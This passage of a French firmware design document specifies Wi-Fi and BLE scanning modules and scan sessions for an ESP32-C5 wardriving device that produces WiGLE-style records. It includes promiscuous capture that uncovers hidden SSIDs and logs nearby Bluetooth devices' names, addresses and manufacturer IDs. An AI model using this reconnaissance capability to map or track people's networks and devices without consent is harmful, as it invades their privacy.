**Fonctionnement.** Une passe = `esp_wifi_scan_start(&cfg, true)` : en actif, le C5 envoie une requête de sonde sur chaque voie et attend les réponses entre `min` et `max` ms ; en passif, il écoute les balises `passive` ms par voie (une balise toutes les 102,4 ms environ, d'où 360 ms par défaut). Les résultats restent dans une liste interne au pilote, lue ici **un enregistrement à la fois** par `esp_wifi_scan_get_ap_record()` : pas de tableau de 20 à 60 enregistrements sur la pile ni en statique. Chaque enregistrement est fusionné dans le tableau de la session : même BSSID, on garde le meilleur RSSI ; nouveau BSSID, on l'ajoute, ou il remplace le plus faible si le tableau est plein. Deux passes trouvent des réseaux qu'une seule rate (réponse de sonde perdue, collision).

**Modèle de données** (`core/include/types.h`)

```c
#define OBS_WPS        0x01
#define OBS_FTM_RESP   0x02
#define OBS_FTM_INIT   0x04
#define OBS_HIDDEN     0x08

typedef struct {                 // 54 octets
    uint8_t  bssid[6];
    char     ssid[33];           // terminée par \0 ; vide si caché
    int8_t   rssi;               // meilleur RSSI de la session (dBm)
    uint8_t  channel;            // voie primaire
    uint8_t  second;             // wifi_second_chan_t
    uint8_t  bw;                 // wifi_bandwidth_t
    uint8_t  auth;               // wifi_auth_mode_t
    uint8_t  pairwise, group;    // wifi_cipher_type_t
    uint8_t  phy;                // bits : 0 b, 1 g, 2 n, 3 a, 4 ac, 5 ax, 6 LR
    uint8_t  flags;              // OBS_*
    char     country[3];         // ex. "FR", vide si non annoncé
    uint16_t t_off_s;            // secondes depuis le début de session
} wifi_obs_t;
```

**Implémentation** — `components/scanners/wifi_scan.c` (`PRIV_REQUIRES esp_wifi esp_timer`)

```c
#include <string.h>
#include "esp_wifi.h"
#include "esp_timer.h"
#include "esp_check.h"
#include "scanners.h"
#include "app_config.h"   // WIFI_MAX, WIFI_SCAN_PASSES, WIFI_ACTIVE_MIN_MS, WIFI_ACTIVE_MAX_MS, WIFI_PASSIVE_MS, WIFI_COUNTRY

static const char *TAG = "wifi_scan";

esp_err_t wifi_scan_init(void)
{
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    ESP_RETURN_ON_ERROR(esp_wifi_init(&cfg), TAG, "init");
    ESP_RETURN_ON_ERROR(esp_wifi_set_storage(WIFI_STORAGE_RAM), TAG, "storage");
    ESP_RETURN_ON_ERROR(esp_wifi_set_mode(WIFI_MODE_STA), TAG, "mode");
    ESP_RETURN_ON_ERROR(esp_wifi_set_country_code(WIFI_COUNTRY, true), TAG, "pays");
    ESP_RETURN_ON_ERROR(esp_wifi_start(), TAG, "start");
    ESP_RETURN_ON_ERROR(esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO), TAG, "bandes");
    ESP_LOGI(TAG, "prêt (%s, 2,4 + 5 GHz)", WIFI_COUNTRY);
    return ESP_OK;
}

static void fill(wifi_obs_t *o, const wifi_ap_record_t *r, uint16_t t)
{
    memcpy(o->bssid, r->bssid, 6);
    memcpy(o->ssid, r->ssid, 32);
    o->ssid[32]  = '\0';
    o->rssi      = r->rssi;
    o->channel   = r->primary;
    o->second    = r->second;
    o->bw        = r->bandwidth;
    o->auth      = r->authmode;
    o->pairwise  = r->pairwise_cipher;
    o->group     = r->group_cipher;
    o->phy       = r->phy_11b | r->phy_11g << 1 | r->phy_11n << 2 | r->phy_11a << 3
                 | r->phy_11ac << 4 | r->phy_11ax << 5 | r->phy_lr << 6;
    o->flags     = (r->wps ? OBS_WPS : 0) | (r->ftm_responder ? OBS_FTM_RESP : 0)
                 | (r->ftm_initiator ? OBS_FTM_INIT : 0) | (o->ssid[0] ? 0 : OBS_HIDDEN);
    memcpy(o->country, r->country.cc, 2);
    o->country[2] = '\0';
    o->t_off_s   = t;
}

static void merge(wifi_obs_t *out, int max, int *n, const wifi_ap_record_t *r, uint16_t t, uint16_t *ignored)
{
    for (int i = 0; i < *n; i++)
        if (memcmp(out[i].bssid, r->bssid, 6) == 0) {          // déjà vu : meilleur RSSI
            if (r->rssi > out[i].rssi) { out[i].rssi = r->rssi; out[i].t_off_s = t; }
            return;
        }
    int slot = *n;
    if (*n == max) {                                              // plein : remplacer le plus faible
        int w = 0;
        for (int i = 1; i < max; i++) if (out[i].rssi < out[w].rssi) w = i;
        (*ignored)++;
        if (out[w].rssi >= r->rssi) return;
        slot = w;
    } else {
        (*n)++;
    }
    fill(&out[slot], r, t);
}

static esp_err_t one_pass(bool passive, wifi_obs_t *out, int max, int *n, int64_t t0_us, uint16_t *ignored)
{
    wifi_scan_config_t sc = {
        .show_hidden = true,
        .scan_type   = passive ? WIFI_SCAN_TYPE_PASSIVE : WIFI_SCAN_TYPE_ACTIVE,
        .scan_time.active  = { .min = WIFI_ACTIVE_MIN_MS, .max = WIFI_ACTIVE_MAX_MS },
        .scan_time.passive = WIFI_PASSIVE_MS,
    };
    int64_t t = esp_timer_get_time();
    esp_err_t err = esp_wifi_scan_start(&sc, true);              // bloquant
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "scan : %s", esp_err_to_name(err));
        esp_wifi_clear_ap_list();
        return err;
    }
    uint16_t total = 0;
    esp_wifi_scan_get_ap_num(&total);
    uint16_t now_s = (uint16_t)((esp_timer_get_time() - t0_us) / 1000000);
    wifi_ap_record_t r;                                           // un seul enregistrement à la fois
    while (esp_wifi_scan_get_ap_record(&r) == ESP_OK)            // libère la liste au fur et à mesure
        merge(out, max, n, &r, now_s, ignored);
    ESP_LOGI(TAG, "passe %s : %u vus, %d gardés au total, %lld ms", passive ? "passive" : "active",
             total, *n, (esp_timer_get_time() - t) / 1000);
    return ESP_OK;
}

// t0_us : début de session (esp_timer) ; passive_last : dernière passe en passif (F8-07)
int wifi_scan_run(wifi_obs_t *out, int max, int64_t t0_us, bool passive_last, uint16_t *ignored)
{
    int n = 0, ok = 0;
    *ignored = 0;
    for (int p = 0; p < WIFI_SCAN_PASSES; p++) {
        bool passive = passive_last && p == WIFI_SCAN_PASSES - 1;
        if (one_pass(passive, out, max, &n, t0_us, ignored) == ESP_OK) ok++;
    }
    return ok ? n : -1;
}
```

Réglages dans `app_config.h` (valeurs de départ, à ajuster par mesure) : `WIFI_COUNTRY "FR"`, `WIFI_SCAN_PASSES 2`, `WIFI_ACTIVE_MIN_MS 30`, `WIFI_ACTIVE_MAX_MS 120`, `WIFI_PASSIVE_MS 200`, `WIFI_PASSIVE_EVERY 5`, `WIFI_MAX` 64 avec PSRAM, 48 sans.

**Capture promiscuous (F8-08, optionnelle)** — après les passes, le C5 écoute les trames de gestion en changeant de voie toutes les 150 ms :

```c
static void on_pkt(void *buf, wifi_promiscuous_pkt_type_t type)     // tâche Wi-Fi : rester court
{
    const wifi_promiscuous_pkt_t *p = buf;
    const uint8_t *f = p->payload;
    int len = p->rx_ctrl.sig_len - 4;                                // sans le FCS
    uint8_t sub = f[0] >> 4;                                          // 8 = balise, 5 = réponse de sonde
    if (type != WIFI_PKT_MGMT || (sub != 8 && sub != 5) || len < 36) return;
    const uint8_t *bssid = f + 16;
    for (int i = 36; i + 2 <= len && i + 2 + f[i + 1] <= len; i += 2 + f[i + 1]) {   // éléments d'info
        const uint8_t id = f[i], l = f[i + 1], *v = f + i + 2;
        if (id == 0 && sub == 5 && l > 0 && v[0]) sniff_note_ssid(bssid, v, l);     // SSID caché révélé
        if (id == 111 && l >= 2) sniff_note_rcoi(bssid, v, l);                       // Roaming Consortium
    }
}
// esp_wifi_set_promiscuous_filter(&(wifi_promiscuous_filter_t){ .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT });
// esp_wifi_set_promiscuous_rx_cb(on_pkt); esp_wifi_set_promiscuous(true);
// boucle : esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE) puis 150 ms, sur la liste des voies ; enfin set_promiscuous(false)
```

**Capacités.** `wifi_caps_str()` construit dès F8 la chaîne au format Android lue par WiGLE (`[WPA2-PSK-CCMP][WPS][ESS]`) : méthode d'authentification (PSK, SAE, EAP, OWE) et chiffrement unicast ; `wifi_cipher_str()` donne aussi le chiffrement de groupe (souvent TKIP conservé pour la compatibilité). F12 la réutilise.

`sniff_note_*()` copient dans une petite table (BSSID → SSID révélé, jusqu'à 3 RCOI en hexadécimal) fusionnée ensuite avec la session ; l'élément 111 contient un octet de nombre, un octet de longueurs (4 bits par OI), puis les OI. Coût : environ 6 s pour 40 voies, et la table en RAM.

**Étapes de dev**

1. `wifi_scan_init()` ; mesurer la RAM avant / après avec `diag_print_mem()`.
2. Une passe active, lecture un par un, log D par réseau ; comparer avec un téléphone (F8-T1).
3. Deux passes et fusion ; compter les réseaux apportés par la 2e passe sur 10 sessions (F8-T2) pour décider de garder 2 passes.
4. Passe passive périodique (F8-07) ; mesurer sa durée.
5. Régler `WIFI_ACTIVE_MAX_MS` et `WIFI_PASSIVE_MS` avec les mesures (F8-T3) ; reporter les durées dans le budget de F10.
6. Optionnel : capture promiscuous (F8-08).

**Points d'attention.** Les champs `phy_11a`, `phy_11ac`, `bandwidth` et `country` de `wifi_ap_record_t` dépendent de la version d'ESP-IDF : vérifier `esp_wifi_types_generic.h` de ta version. Toujours vider la liste du pilote, même en cas d'erreur. Un SSID peut contenir n'importe quel octet (échappement CSV en F12). `merge()` tourne en O(n²) : sans importance pour 64 réseaux. Une passe passive sur toutes les voies dure plusieurs secondes de plus : la réserver à une session sur `WIFI_PASSIVE_EVERY`. En promiscuous, le callback tourne dans la tâche Wi-Fi : copier et sortir, jamais de log.

**Logs.** I : prêt ; par passe, type, nombre vu, total gardé, durée. D : une ligne par réseau (BSSID, RSSI, voie, auth). E : échec d'une passe.

**Debug.** `esp_log_level_set("wifi", ESP_LOG_DEBUG)` pour le pilote (très bavard). Un analyseur Wi-Fi sur téléphone sert de référence. Si 5 GHz n'apparaît jamais : mode de bande, code pays.

**RAM.** Pilote Wi-Fi : plusieurs dizaines de Ko dès `esp_wifi_init()`, **à mesurer**. Liste interne du pilote pendant une passe : environ 100 o par réseau trouvé, libérée par la lecture. Résultats : `WIFI_MAX` × 54 o dans la session (3,5 Ko pour 64).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F8-T1 | Système | Scan à côté d'un téléphone (analyseur Wi-Fi). | Tous les réseaux > −80 dBm du téléphone présents, 2,4 et 5 GHz ; voies, sécurité et largeur cohérentes. |
| F8-T2 | Analyse | 10 sessions avec 1 puis 2 passes, au même endroit. | Gain de la 2e passe (réseaux en plus) et coût (secondes) consignés ; choix de `WIFI_SCAN_PASSES` justifié. |
| F8-T3 | Analyse | Durées d'une passe active et d'une passe passive. | Valeurs consignées ; passe active < 8 s. |
| F8-T4 | Endurance | 50 scans consécutifs. | 0 erreur ; minimum de RAM stable à 1 Ko près. |
| F8-T5 | Intégration | Lieu avec plus de `WIFI_MAX` réseaux. | `WIFI_MAX` gardés ; aucun gardé plus faible qu'un ignoré ; ignorés comptés. |
| F8-T6 | Système | Réseau caché de test (point d'accès de téléphone, SSID masqué). | Présent avec SSID vide et `OBS_HIDDEN` ; avec F8-08, SSID révélé après connexion d'un client. |
| F8-T7 | Inspection | Relecture du code et de `menuconfig`. | Aucun `esp_wifi_connect()` ; stockage en RAM. |

## F9 — Scan BLE (capture maximale)

**Objectif.** Repérer le plus grand nombre possible d'appareils Bluetooth Low Energy, y compris les annonces BLE 5 étendues et longue portée (Coded PHY) que l'ESP32-C5 sait recevoir, et garder pour chacun tout ce que ses annonces révèlent.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F9-01 | Scan étendu BLE 5 (`ble_gap_ext_disc`) simultanément sur les PHY 1M et Coded (longue portée), annonces classiques et étendues. | DOIT | T |
| F9-02 | Scan actif par défaut (réponses de scan, donc plus de noms) ; passif possible par `BLE_PASSIVE`. | DOIT | T |
| F9-03 | Pas de filtre de doublons dans le contrôleur ; dédoublonnage logiciel par adresse, RSSI max et complément des champs au fil des rapports. | DOIT | T |
| F9-04 | Par appareil : adresse et sa nature (publique, aléatoire statique, RPA, non résolvable), RSSI max, nom (complet de préférence), identifiant fabricant (Company ID), puissance d'émission annoncée, apparence, jusqu'à 3 UUID de service 16 bits, indicateurs connectable / scannable / réponse reçue / étendue / Coded, instant de l'observation. | DOIT | T |
| F9-05 | Table pleine : l'appareil le plus faible est remplacé, les ignorés sont comptés. | DOIT | T |
| F9-06 | L'appel rend la main au plus tard `duration_ms` + 2 s après. | DOIT | T |
| F9-07 | Wi-Fi puis BLE enchaînés 50 fois sans erreur ni baisse du minimum de RAM. | DOIT | T |

**Possible / pas possible avec l'ESP32-C5.** Le C5 ne fait que du BLE : le Bluetooth classique (enceintes, kits mains libres anciens) est invisible, donc aucune ligne WiGLE de type `BT`, seulement `BLE`. Il reçoit les PHY 1M et Coded (longue portée) et les annonces étendues BLE 5 ; les annonces périodiques demanderaient une synchronisation par appareil, hors périmètre. Un appareil qui n'émet pas d'annonce (téléphone verrouillé, appareil déjà connecté) reste invisible. Les téléphones changent d'adresse aléatoire toutes les 10 à 15 minutes environ : un même appareil peut apparaître sous plusieurs adresses. Le scan actif émet des requêtes de scan (avec une adresse aléatoire du C5) : c'est le prix des noms supplémentaires. Les annonces étendues de plus de 229 octets arrivent en fragments : seuls les fragments complets sont décodés.

**Fonctionnement.** NimBLE (contrôleur + hôte dans sa propre tâche) reçoit les annonces et appelle le callback avec `BLE_GAP_EVENT_EXT_DISC` pour chaque rapport : adresse, RSSI, propriétés (`props`), PHY primaire, données. Sur deux PHY, le contrôleur alterne entre 1M et Coded : chacun reçoit une fenêtre de 50 ms toutes les 100 ms. Sans filtre de doublons, un même appareil remonte plusieurs fois : le RSSI max et les champs manquants (souvent le nom, qui n'est que dans la réponse de scan) se complètent. `ble_hs_adv_parse_fields()` décode les structures AD (nom, données fabricant, puissance, apparence, UUID).

**Configuration.** Bloc « BLE (F9) » de `sdkconfig.defaults` (ci-dessus, vérifié sur ESP-IDF 6.3) : observateur seul, sans GATT ni sécurité, `CONFIG_BT_NIMBLE_EXT_ADV=y` (sans lui, `ble_gap_ext_disc()` et `struct ble_gap_ext_disc_desc` ne sont pas compilés), `EXT_SCAN`, Coded PHY, pas de synchronisation périodique, allocations de l'hôte en PSRAM, pile hôte de 5 Ko.

**Décodage.** Dans le firmware, les structures AD sont décodées par `ble_adv_parse()` (`ble_adv.c`, pure et testée) plutôt que par `ble_hs_adv_parse_fields()` : le nom complet l'emporte sur le nom court, les UUID 16 bits viennent aussi des données de service (AD 0x16), une structure tronquée garde les champs qui précèdent. La table est gérée par `ble_obs_find_or_add()` (pure) ; le code ci-dessous reste le principe.

**Modèle de données** (`core/include/types.h`)

```c
#define BOBS_CONN   0x01      // connectable
#define BOBS_SCAN   0x02      // scannable
#define BOBS_RSP    0x04      // réponse de scan reçue
#define BOBS_EXT    0x08      // annonce étendue (BLE 5)
#define BOBS_CODED  0x10      // reçue sur Coded PHY

typedef struct {              // 56 octets
    uint8_t  addr[6];         // ordre d'affichage (octet de poids fort en premier)
    uint8_t  addr_kind;       // 0 publique, 1 aléatoire statique, 2 RPA, 3 non résolvable
    int8_t   rssi;            // max de la session
    int8_t   tx_power;        // dBm annoncés, 127 = absent
    uint8_t  flags;           // BOBS_*
    uint8_t  n_uuid16;
    uint16_t mfgr_id;         // Company ID, 0xFFFF = absent
    uint16_t appearance;      // 0 = absent
    uint16_t uuid16[3];
    char     name[32];
    uint16_t t_off_s;         // secondes depuis le début de session
} ble_obs_t;
```

**Implémentation** — `components/scanners/ble_scan.c` (`PRIV_REQUIRES bt esp_timer`)

```c
#include <string.h>
#include "freertos/semphr.h"
#include "esp_timer.h"
#include "nimble/nimble_port.h"
#include "nimble/nimble_port_freertos.h"
#include "host/ble_hs.h"
#include "esp_check.h"
#include "scanners.h"
#include "app_config.h"   // BLE_MAX, BLE_PASSIVE, BLE_CODED

static const char *TAG = "ble_scan";
static SemaphoreHandle_t s_synced, s_done;
static uint8_t s_own_addr_type;
static ble_obs_t *s_out;
static int s_max, s_n;
static uint16_t s_ignored;
static int64_t s_t0;

static void on_sync(void) { ble_hs_id_infer_auto(0, &s_own_addr_type); xSemaphoreGive(s_synced); }
static void host_task(void *arg) { nimble_port_run(); nimble_port_freertos_deinit(); }

static uint8_t addr_kind(const ble_addr_t *a)
{
    if (a->type == BLE_ADDR_PUBLIC) return 0;
    switch (a->val[5] >> 6) { case 3: return 1; case 1: return 2; default: return 3; }
}

static ble_obs_t *find_or_add(const ble_addr_t *a, int8_t rssi)
{
    uint8_t m[6];
    for (int i = 0; i < 6; i++) m[i] = a->val[5 - i];            // NimBLE : poids faible en premier
    for (int i = 0; i < s_n; i++) if (memcmp(s_out[i].addr, m, 6) == 0) return &s_out[i];
    int slot = s_n;
    if (s_n == s_max) {                                            // plein : remplacer le plus faible
        int w = 0;
        for (int i = 1; i < s_max; i++) if (s_out[i].rssi < s_out[w].rssi) w = i;
        s_ignored++;
        if (s_out[w].rssi >= rssi) return NULL;
        slot = w;
    } else {
        s_n++;
    }
    ble_obs_t *o = &s_out[slot];
    memset(o, 0, sizeof *o);
    memcpy(o->addr, m, 6);
    o->addr_kind = addr_kind(a);
    o->rssi = rssi; o->tx_power = 127; o->mfgr_id = 0xFFFF;
    o->t_off_s = (uint16_t)((esp_timer_get_time() - s_t0) / 1000000);
    return o;
}

static void parse_fields(ble_obs_t *o, const uint8_t *d, uint8_t len)
{
    struct ble_hs_adv_fields f;
    if (ble_hs_adv_parse_fields(&f, d, len) != 0) return;
    if (f.name_len && (!o->name[0] || f.name_is_complete)) {
        size_t n = f.name_len < sizeof o->name - 1 ? f.name_len : sizeof o->name - 1;
        memcpy(o->name, f.name, n); o->name[n] = '\0';
    }
    if (f.mfg_data_len >= 2) o->mfgr_id = f.mfg_data[0] | f.mfg_data[1] << 8;    // little-endian
    if (f.tx_pwr_lvl_is_present) o->tx_power = f.tx_pwr_lvl;
    if (f.appearance_is_present) o->appearance = f.appearance;
    for (int i = 0; i < f.num_uuids16 && o->n_uuid16 < 3; i++) {
        uint16_t u = f.uuids16[i].value; bool dup = false;
        for (int j = 0; j < o->n_uuid16; j++) dup |= o->uuid16[j] == u;
        if (!dup) o->uuid16[o->n_uuid16++] = u;
    }
}

static int on_gap(struct ble_gap_event *e, void *arg)          // tâche hôte NimBLE : rester court
{
    if (e->type == BLE_GAP_EVENT_EXT_DISC) {
        const struct ble_gap_ext_disc_desc *d = &e->ext_disc;
        ble_obs_t *o = find_or_add(&d->addr, d->rssi);
        if (!o) return 0;
        if (d->rssi > o->rssi) o->rssi = d->rssi;
        if (d->props & BLE_HCI_ADV_CONN_MASK)     o->flags |= BOBS_CONN;
        if (d->props & BLE_HCI_ADV_SCAN_MASK)     o->flags |= BOBS_SCAN;
        if (d->props & BLE_HCI_ADV_SCAN_RSP_MASK) o->flags |= BOBS_RSP;
        if (!(d->props & BLE_HCI_ADV_LEGACY_MASK)) o->flags |= BOBS_EXT;
        if (d->prim_phy == BLE_HCI_LE_PHY_CODED)  o->flags |= BOBS_CODED;
        if (d->data_status == BLE_GAP_EXT_ADV_DATA_STATUS_COMPLETE && d->length_data)
            parse_fields(o, d->data, d->length_data);
    } else if (e->type == BLE_GAP_EVENT_DISC_COMPLETE) {
        xSemaphoreGive(s_done);
    }
    return 0;
}

esp_err_t ble_scan_init(void)
{
    s_synced = xSemaphoreCreateBinary();
    s_done   = xSemaphoreCreateBinary();
    ESP_RETURN_ON_ERROR(nimble_port_init(), TAG, "nimble_port_init");
    ble_hs_cfg.sync_cb = on_sync;
    nimble_port_freertos_init(host_task);
    if (xSemaphoreTake(s_synced, pdMS_TO_TICKS(5000)) != pdTRUE) { ESP_LOGE(TAG, "hôte non synchronisé"); return ESP_ERR_TIMEOUT; }
    ESP_LOGI(TAG, "prêt (1M%s, %s)", BLE_CODED ? " + Coded" : "", BLE_PASSIVE ? "passif" : "actif");
    return ESP_OK;
}

int ble_scan_run(ble_obs_t *out, int max, int duration_ms, int64_t t0_us, uint16_t *ignored)
{
    // unités de 0,625 ms : 160 = 100 ms. Sur deux PHY, fenêtre = moitié de l'intervalle chacun.
    struct ble_gap_ext_disc_params p1m   = { .itvl = 160, .window = BLE_CODED ? 80 : 160, .passive = BLE_PASSIVE };
    struct ble_gap_ext_disc_params coded = { .itvl = 160, .window = 80, .passive = BLE_PASSIVE };
    s_out = out; s_max = max; s_n = 0; s_ignored = 0; s_t0 = t0_us;
    xSemaphoreTake(s_done, 0);

    int rc = ble_gap_ext_disc(s_own_addr_type, duration_ms / 10,   // durée en unités de 10 ms
                              0,                                    // période : un seul scan
                              0,                                    // pas de filtre de doublons
                              BLE_HCI_SCAN_FILT_NO_WL, 0,
                              &p1m, BLE_CODED ? &coded : NULL, on_gap, NULL);
    if (rc != 0) { ESP_LOGE(TAG, "ble_gap_ext_disc rc=%d", rc); return -1; }
    if (xSemaphoreTake(s_done, pdMS_TO_TICKS(duration_ms + 2000)) != pdTRUE) {
        ble_gap_disc_cancel();
        ESP_LOGE(TAG, "fin de scan non reçue");
        return -1;
    }
    *ignored = s_ignored;
    ESP_LOGI(TAG, "%d appareils, %u ignorés", s_n, s_ignored);
    return s_n;
}
```

Réglages dans `app_config.h` : `BLE_SCAN_MS 10000`, `BLE_PASSIVE 0`, `BLE_CODED 1`, `BLE_MAX` 128 avec PSRAM, 64 sans.

**Étapes de dev**

1. Options `menuconfig` ; mesurer la RAM avant / après `ble_scan_init()`.
2. Scan 1M seul, passif, avec affichage après le scan (adresse, RSSI, nom, fabricant).
3. Passer en actif : compter les noms gagnés (F9-T2).
4. Ajouter Coded PHY ; vérifier avec un émetteur longue portée de test (F9-T3), par exemple un second module ESP32-C5 qui annonce en Coded.
5. Enchaîner Wi-Fi puis BLE, test d'endurance.

**Points d'attention.** Le callback tourne dans la tâche hôte NimBLE : pas de log, pas d'attente ; `ble_hs_adv_parse_fields()` pose environ 100 o sur sa pile, d'où la pile de 5 Ko. Le tableau `s_out` est écrit par la tâche hôte et lu par `scan_task` seulement après `s_done`. Sans filtre de doublons, un lieu fréquenté génère des centaines de rapports par seconde ; la recherche linéaire dans 128 entrées reste négligeable à 240 MHz, mais pas au-delà de quelques milliers. Les noms de champs (`props`, `prim_phy`, `data_status`, masques `BLE_HCI_ADV_*`) et la signature de `ble_gap_ext_disc()` sont à vérifier dans `host/ble_gap.h` de ta version. Le Company ID est en little-endian dans l'annonce. Un nom peut contenir des virgules ou des octets non UTF-8 : échappement en F12.

**Logs.** I : prêt (PHY, mode) ; nombre d'appareils et ignorés. E : erreur de démarrage, fin de scan non reçue. Le détail par appareil s'affiche après le scan (F10, niveau D), jamais dans le callback.

**Debug.** `CONFIG_BT_NIMBLE_LOG_LEVEL` pour l'hôte. Une application « scanner BLE » (nRF Connect) montre ce qui émet réellement autour, avec le PHY et le Company ID. `rc` de `ble_gap_ext_disc()` : `BLE_HS_ENOTSUP` = fonctions BLE 5 non activées dans `menuconfig`.

**RAM.** Contrôleur et hôte NimBLE : plusieurs dizaines de Ko, **à mesurer** ; désactiver les rôles inutiles réduit ce coût. Résultats : `BLE_MAX` × 56 o dans la session (7 Ko pour 128).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F9-T1 | Système | Téléphone avec nRF Connect qui annonce avec un nom et des données fabricant, à 1 m. | Présent : RSSI > −70 dBm, nom et Company ID corrects. |
| F9-T2 | Analyse | Même lieu, 10 scans passifs puis 10 actifs. | Gain en noms du scan actif consigné. |
| F9-T3 | Intégration | Émetteur de test en annonce étendue sur Coded PHY. | Présent avec `BOBS_EXT` et `BOBS_CODED` ; absent si `BLE_CODED` = 0. |
| F9-T4 | Intégration | Lieu fréquenté, 10 scans. | Aucune adresse en double ; ignorés comptés au-delà de `BLE_MAX` ; aucun gardé plus faible qu'un ignoré. |
| F9-T5 | Intégration | Wi-Fi puis BLE enchaînés 50 fois. | 0 erreur ; minimum de RAM stable à 1 Ko près. |
| F9-T6 | Robustesse | `duration_ms` = 1000. | Retour en moins de 3 s. |

## F10 — Session de scan (`scan_task`)

**Objectif.** Assembler trois lectures GNSS, le scan Wi-Fi et le scan BLE en une session numérotée, lancée toutes les `s_interval_s` secondes, en continu ou à la demande, et la remettre à `cloud` sans copie. C'est le cœur du projet et le premier jalon démontrable.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F10-01 | Une session démarre toutes les `s_interval_s` secondes (± 1 s, sans dérive), la première dès le démarrage ; `s_interval_s` = 0 enchaîne les sessions sans pause (mode continu). | DOIT | T |
| F10-02 | Ordre fixe : identifiant, heure, position 0 (attente ≤ `GPS_WAIT_S`), Wi-Fi, position 1, BLE, position 2, durée. | DOIT | I |
| F10-03 | L'identifiant augmente de 1 à chaque session, y compris après un redémarrage (NVS). | DOIT | T |
| F10-04 | Une étape en échec n'interrompt pas la session ; l'échec est visible (position invalide, compteur = −1). | DOIT | T |
| F10-05 | `session_request_now()` lance une session en moins de 1 s si aucune n'est en cours ; sinon juste après la session courante. | DOIT | T |
| F10-06 | `session_set_interval(s)` accepte 0 ou \[60, 3600\], refuse le reste, et s'applique sans attendre la fin de l'attente en cours. | DOIT | T |
| F10-07 | Durée d'une session < 60 s (budget ci-dessous). | DOIT | A |
| F10-08 | Une ligne de résumé I par session ; en D, une ligne par réseau et par appareil. | DOIT | D |
| F10-09 | La session est remplie directement dans un emplacement de la file de `cloud` (F12), sans copie intermédiaire. | DOIT | I |
| F10-10 | Sans heure système valide, l'heure UTC du premier fix GNSS règle l'horloge (repli de F6). | DEVRAIT | T |

**Possible / pas possible.** Les sessions ne se chevauchent pas : une seule radio, une seule `scan_task`. En mode continu, le boîtier scanne en permanence, ce qui maximise la couverture mais remplit la file plus vite (F12) ; la consommation du boîtier augmente aussi. Trois lectures GNSS par session permettent d'attribuer à chaque réseau la position la plus proche dans le temps (utile si le boîtier se déplace) ; elles ne donnent pas une trajectoire continue. Si le boîtier bouge vite, l'erreur de position d'une observation reste de l'ordre de la vitesse × la moitié de l'écart entre deux fixes.

**Budget de durée** (maxima ; remplacer par les mesures de F7-T5, F8-T3, F9)

| Étape | Maximum |
| --- | --- |
| Identifiant (NVS) | < 50 ms |
| Position 0 | `GPS_WAIT_S` + 2 s = 12 s (≈ 1 s une fois le GNSS chaud) |
| Wi-Fi, 2 passes actives | 2 × 8 s = 16 s |
| Position 1 | 2 s |
| BLE | `BLE_SCAN_MS` + 2 s = 12 s |
| Position 2 | 2 s |
| **Total** | **< 44 s**, d'où l'intervalle minimal de 60 s |

**Modèle de données** (`core/include/session_types.h` : à part de `types.h`, qui reste compilable sur PC sans `app_config.h` ; avec `wifi_obs_t` de F8 et `ble_obs_t` de F9 ; le firmware ajoute `bool time_valid`, heure valide au début, pour F6-05)

```c
typedef struct {
    uint32_t       id;
    int64_t        start_utc;        // 0 si heure inconnue au début
    uint32_t       duration_ms;
    gps_position_t fix[3];           // début, entre Wi-Fi et BLE, fin
    uint16_t       fix_t_off[3];     // secondes depuis le début de session
    int16_t        wifi_count;       // -1 = scan en erreur
    uint16_t       wifi_ignored;
    int16_t        ble_count;        // -1 = scan en erreur
    uint16_t       ble_ignored;
    wifi_obs_t     wifi[WIFI_MAX];
    ble_obs_t      ble[BLE_MAX];
} scan_session_t;                    // ≈ 10,8 Ko (64 Wi-Fi / 128 BLE), ≈ 6,3 Ko (48 / 64)
```

**Fonctionnement.** `scan_task` calcule l'échéance suivante à partir du début de la session précédente (pas de dérive) et attend une notification avec `xTaskNotifyWait()` : `NOTIF_SCAN_NOW` (session immédiate) ou `NOTIF_RECONF` (intervalle changé). L'attente est découpée en tranches de 10 s pour nourrir le watchdog (F14). La session est écrite dans l'emplacement que fournit `cloud_session_begin()`, puis confiée à la file par `cloud_session_commit()` (F12). Une passe Wi-Fi sur `WIFI_PASSIVE_EVERY` est passive (F8-07). Les positions 1 et 2 sont lues sans attente (une seule requête AT) : le GNSS est déjà chaud.

**Implémentation** — `components/session/session.c` (`REQUIRES core gps scanners cloud cellular` ; `PRIV_REQUIRES nvs_flash esp_timer`)

```c
#include <string.h>
#include <time.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "esp_timer.h"
#include "esp_task_wdt.h"
#include "nvs.h"
#include "session.h"
#include "gps.h"
#include "scanners.h"
#include "cloud.h"
#include "cellular.h"          // time_is_valid(), time_set_utc()
#include "diag.h"
#include "app_config.h"

#define NOTIF_SCAN_NOW  (1u << 0)
#define NOTIF_RECONF    (1u << 1)
// WDT_SLICE_MS : app_config.h

static const char *TAG = "session";
static TaskHandle_t s_task;
static volatile uint32_t s_interval_s = SCAN_INTERVAL_S;

static uint32_t next_id(void)
{
    nvs_handle_t h; uint32_t id = 0;
    if (nvs_open("session", NVS_READWRITE, &h) != ESP_OK) return 0;
    nvs_get_u32(h, "id", &id);                    // NOT_FOUND au premier démarrage : id = 0
    id++;
    if (nvs_set_u32(h, "id", id) != ESP_OK || nvs_commit(h) != ESP_OK)
        ESP_LOGW(TAG, "id %lu non sauvegardé", (unsigned long)id);
    nvs_close(h);
    return id;
}

static uint16_t secs(int64_t t0) { return (uint16_t)((esp_timer_get_time() - t0) / 1000000); }

static void log_details(const scan_session_t *s)               // niveau D : retiré du binaire en release
{
    for (int i = 0; i < s->wifi_count; i++) {
        const wifi_obs_t *w = &s->wifi[i];
        ESP_LOGD(TAG, "W %02x:%02x:%02x:%02x:%02x:%02x %4d ch%3u auth%u \"%s\"", w->bssid[0], w->bssid[1],
                 w->bssid[2], w->bssid[3], w->bssid[4], w->bssid[5], w->rssi, w->channel, w->auth, w->ssid);
    }
    for (int i = 0; i < s->ble_count; i++) {
        const ble_obs_t *b = &s->ble[i];
